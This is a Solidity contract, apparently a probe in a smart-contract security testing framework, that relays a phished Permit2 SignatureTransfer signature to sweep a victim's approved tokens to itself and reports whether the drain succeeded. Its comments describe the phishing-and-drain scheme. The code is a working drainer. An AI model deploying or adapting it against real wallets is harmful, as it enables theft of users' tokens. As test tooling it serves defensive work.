// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IProbe} from "../core/IProbe.sol";

/// @dev minimal self-contained view of the Permit2 SignatureTransfer ABI this probe calls. The
///      struct field layout matches canonical Uniswap Permit2 exactly; the probe stays generic
///      over any Permit2-ABI contract.
interface IPermit2Signature {
    struct TokenPermissions {
        address token;
        uint256 amount;
    }

    struct PermitTransferFrom {
        TokenPermissions permitted;
        uint256 nonce;
        uint256 deadline;
    }

    struct SignatureTransferDetails {
        address to;
        uint256 requestedAmount;
    }

    function permitTransferFrom(
        PermitTransferFrom memory permit,
        SignatureTransferDetails calldata transferDetails,
        address owner,
        bytes calldata signature
    ) external;
}

interface IERC20Bal2 {
    function balanceOf(address) external view returns (uint256);
}

/// @title Permit2SignatureProbe - relay a phished Permit2 SignatureTransfer and sweep in one call
/// @notice A2 (signature class), Permit2 SignatureTransfer path. A victim who has approved the
///         Permit2 contract on a token is phished into signing a `PermitTransferFrom`. The drainer
///         calls `Permit2.permitTransferFrom(permit, {to: drainer, requestedAmount}, owner, sig)`,
///         which pulls the tokens straight to the drainer - no on-chain allowance step.
///
///         The signed message binds the SPENDER to `msg.sender` of `permitTransferFrom` (this
///         probe), so the captured signature must name this probe as the relayer. Parameterized
///         only by the captured artifact (permit2, token, amount, nonce, deadline, signature).
///         Never reverts on a blocked attempt -> canonical Permit2 that rejects the signature is
///         SAFE for the loss oracle.
contract Permit2SignatureProbe is IProbe {
    address public immutable permit2;
    address public immutable token;
    uint256 public immutable amount;
    uint256 public immutable nonce;
    uint256 public immutable deadline;
    bytes internal sig;

    constructor(address permit2_, address token_, uint256 amount_, uint256 nonce_, uint256 deadline_, bytes memory sig_)
    {
        permit2 = permit2_;
        token = token_;
        amount = amount_;
        nonce = nonce_;
        deadline = deadline_;
        sig = sig_;
    }

    function id() external pure returns (string memory) {
        return "permit.permit2-signature";
    }

    function attempt(address subject) external returns (bool drained) {
        uint256 beforeSelf = IERC20Bal2(token).balanceOf(address(this));
        IPermit2Signature.PermitTransferFrom memory p = IPermit2Signature.PermitTransferFrom({
            permitted: IPermit2Signature.TokenPermissions({token: token, amount: amount}),
            nonce: nonce,
            deadline: deadline
        });
        IPermit2Signature.SignatureTransferDetails memory d =
            IPermit2Signature.SignatureTransferDetails({to: address(this), requestedAmount: amount});
        try IPermit2Signature(permit2).permitTransferFrom(p, d, subject, sig) {} catch {}
        drained = IERC20Bal2(token).balanceOf(address(this)) > beforeSelf;
    }
}
